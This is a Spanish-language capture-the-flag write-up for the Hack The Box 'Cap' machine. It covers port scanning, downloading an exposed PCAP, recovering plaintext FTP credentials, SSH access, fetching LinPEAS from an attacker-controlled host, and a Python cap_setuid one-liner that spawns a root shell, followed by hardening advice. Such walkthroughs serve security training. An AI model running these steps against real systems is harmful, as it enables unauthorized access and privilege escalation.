# **Explotación de Máquina Cap (Hack The Box)**

![Nivel: Fácil](https://img.shields.io/badge/Nivel-Fácil-green) ![Tema: Network Analysis + Capabilities Escalation](https://img.shields.io/badge/Tema-Network%20Analysis%20%2B%20Capabilities-blue)

## **Descripción**
Este repositorio documenta la explotación completa de la máquina **Cap** de Hack The Box, que presenta:
1. Exposición de credenciales en tráfico de red FTP
2. Análisis de archivos PCAP
3. Escalada de privilegios mediante capacidades de Python

**Tiempo estimado**: 30-45 minutos  
**Dificultad**: Fácil  
**Sistema operativo**: Linux

## **Índice**
1. [Reconocimiento](#reconocimiento)
2. [Análisis de Servicios](#análisis-de-servicios)
3. [Extracción de Credenciales](#extracción-de-credenciales)
4. [Acceso Inicial](#acceso-inicial)
5. [Escalada de Privilegios](#escalada-de-privilegios)
6. [Conclusión](#conclusión)

## **Reconocimiento**

### 1. Escaneo de Puertos
```bash
nmap -p- --open -sS -sC -sV --min-rate 5000 -n -Pn 10.10.10.250 -oN escaneo
```

**Resultados**:
- **Puerto 21/tcp**: FTP - vsftpd 3.0.3
- **Puerto 22/tcp**: SSH - OpenSSH 8.2p1 Ubuntu
- **Puerto 80/tcp**: HTTP - gunicorn

### 2. Análisis Web
- Acceso a `http://10.10.10.250/`
- **Sección crítica**: "Security Snapshot" en `/data/`
- **Parámetro vulnerable**: `id` (permite descargar archivos PCAP)

## **Análisis de Servicios**

### 3. Descarga de Archivo PCAP
```bash
wget http://10.10.10.250/data/0
mv 0 capture.pcap
```

### 4. Análisis con Wireshark
- Filtro aplicado: `ftp`
- **Paquetes identificados**: FTP DATA (credenciales en texto claro)

## **Extracción de Credenciales**

### 5. Análisis Manual del PCAP
```bash
strings capture.pcap | grep -i "user\|pass"
```

**Credenciales encontradas**:
- Usuario: `nathan`
- Contraseña: `Buck3tH4TF0RM3!`

## **Acceso Inicial**

### 6. Conexión SSH
```bash
ssh nathan@10.10.10.250
```

### 7. Flag de Usuario
```bash
find / -name user.txt 2>/dev/null
cat /home/nathan/user.txt
```
- **User Flag**: `e40c7d8824f......`

## **Escalada de Privilegios**

### 8. Enumeración con LinPEAS
```bash
# Transferencia de linpeas
wget http://TU_IP:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh
```

### 9. Identificación de Capacidades
**Hallazgo crítico**:
```bash
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

### 10. Explotación de Capacidades
```python
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### 11. Flag de Root
```bash
cat /root/root.txt
```
- **Root Flag**: `6b5e43a7e3a......`

## **Conclusión**

### Vulnerabilidades Críticas
1. **Exposición de tráfico FTP en texto claro**
2. **Archivos PCAP accesibles sin autenticación**
3. **Capacidades peligrosas en Python 3.8**

### Hardening Recomendado
- Implementar FTPS o SFTP instead of FTP
- Restringir acceso a archivos de captura de red
- Revisar y eliminar capacidades innecesarias en binarios
- Implementar segmentación de red

### Técnicas Aplicadas
1. **Análisis de tráfico de red** (PCAP analysis)
2. **Extracción de strings** de archivos binarios
3. **Explotación de capacidades** de Linux
4. **Enumeración automatizada** con LinPEAS

---

**Herramientas utilizadas**:
- Nmap
- Wireshark
- Strings
- LinPEAS
- Python

**Referencias**:
- [Hack The Box - Cap](https://app.hackthebox.com/machines/Cap)
- [Linux Capabilities Exploitation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities)
- [PCAP Analysis Techniques](https://www.wireshark.org/docs/wsug_html_chunked/)

**Tags**: `#HackTheBox #Cap #PCAP #FTP #Capabilities #PrivEsc #CTF`

---

## **Lecciones Aprendidas**
- El tráfico no cifrado (FTP) expone credenciales críticas
- Los archivos PCAP pueden contener información sensible
- Las capacidades de Linux son vectores potentes de escalada
- La enumeración sistemática es esencial en penetration testing
